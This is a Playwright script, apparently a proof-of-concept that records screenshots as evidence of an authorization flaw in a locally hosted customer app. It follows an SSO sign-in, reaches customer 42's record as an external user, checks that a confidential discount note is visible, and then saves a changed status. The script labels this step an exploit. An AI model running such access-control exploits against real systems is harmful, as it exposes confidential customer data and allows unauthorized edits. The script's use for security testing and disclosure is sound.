import { chromium } from 'playwright';
import fs from 'node:fs';

fs.mkdirSync('evidence', { recursive: true });

const browser = await chromium.launch({ headless: true, args: ['--no-sandbox'] });
const context = await browser.newContext({
  viewport: { width: 1440, height: 900 },
  deviceScaleFactor: 1,
});
const page = await context.newPage();

await page.goto('http://127.0.0.1:5100/customers/42', { waitUntil: 'networkidle' });
await page.getByRole('heading', { name: 'Sign in' }).waitFor();
await page.screenshot({ path: 'evidence/01-start.png', fullPage: true });

await page.getByRole('link', { name: 'Continue with SSO' }).click();
await page.waitForURL('**/customers/42');
await page.getByRole('heading', { name: 'Northwind Manufacturing' }).waitFor();
await page.getByText('external.user@example.net').waitFor();
await page.getByText('Renewal discount approved — confidential').waitFor();
await page.screenshot({ path: 'evidence/02-exploit.png', fullPage: true });

await page.locator('#status').fill('Billing review requested');
await page.getByRole('button', { name: 'Save changes' }).click();
await page.waitForURL('**/customers/42');
await page.getByText('Billing review requested', { exact: true }).first().waitFor();
await page.screenshot({ path: 'evidence/03-result.png', fullPage: true });

fs.writeFileSync('evidence/final-page.html', await page.content());
fs.writeFileSync('evidence/final-url.txt', `${page.url()}\n`);

await browser.close();
